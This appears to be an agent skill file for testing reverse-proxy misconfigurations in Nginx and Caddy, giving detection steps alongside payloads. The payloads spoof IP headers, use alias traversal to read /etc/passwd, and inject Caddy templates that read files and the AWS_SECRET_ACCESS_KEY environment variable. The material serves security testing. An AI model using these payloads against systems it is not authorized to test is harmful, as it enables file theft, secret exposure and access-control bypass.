---
name: reverse-proxy-misconfigurations
description: "Reverse proxy misconfig testing (Nginx/Caddy/Varnish). Use when a proxy fronts backends — test spoofable IP headers, alias traversal, missing root, and template injection."
metadata:
  user-invocable: "true"
---

# Reverse Proxy Misconfigurations

## Shortcut
Probe the common proxy bugs: spoof `X-Forwarded-For`/`X-Real-IP` to bypass IP ACLs/rate limits; test Nginx off-by-slash alias traversal (`/static../`); check for missing `root` location exposing config; and for Caddy `templates`, inject Go template expressions via a reflected header (`{{readFile}}`).

## Detection
- IP spoof: add `X-Forwarded-For: 127.0.0.1` to a blocked/admin endpoint; access/limit change = trusted header.
- Alias traversal: if `location /assets` + `alias /path/`, request `/assets../` and see if you climb out.
- Caddy SSTI: send `Referer: {{now}}` and look for a rendered timestamp in the response.
- False positives: a proxy that overwrites the header (`proxy_set_header X-Forwarded-For $remote_addr`) isn't spoofable. Confirm your value actually reached the backend logic.

## Payloads
Spoofable client-IP headers:
```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
```
Nginx off-by-slash alias traversal:
```
GET /assets../../etc/passwd         # when: location /assets { alias /var/www/; }
```
Nginx missing-root config read:
```
GET /nginx.conf                     # when root set globally without a / location
```
Caddy template injection (reflected header):
```
Referer: {{readFile "/etc/passwd"}}
Referer: {{env "AWS_SECRET_ACCESS_KEY"}}
Referer: {{listFiles "/"}}
```

## Bypasses
- 40x on a path -> path-normalization bypasses: `/admin/`, `/admin;/`, `/admin/.`, `/%2e/admin`, `/./admin` ([bypass-url-parser](https://github.com/laluka/bypass-url-parser)).
- `..;/` for Nginx-dir vs Tomcat-`/../` desync to reach protected servlets.

## Escalation & Impact
- IP-ACL/rate-limit bypass -> reach admin/internal endpoints. Alias traversal / missing root -> arbitrary file read. Caddy template -> file read / env secrets -> often creds -> deeper compromise.
- Demonstrate with one file read or an accessed restricted endpoint.

## Tools
- [gixy](https://github.com/yandex/gixy) (Nginx config audit), [Kyubi](https://github.com/shiblisec/Kyubi) (alias traversal), [bypass-url-parser](https://github.com/laluka/bypass-url-parser).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Reverse%20Proxy%20Misconfigurations
- https://blog.detectify.com/industry-insights/common-nginx-misconfigurations-that-leave-your-web-server-ope-to-attack/
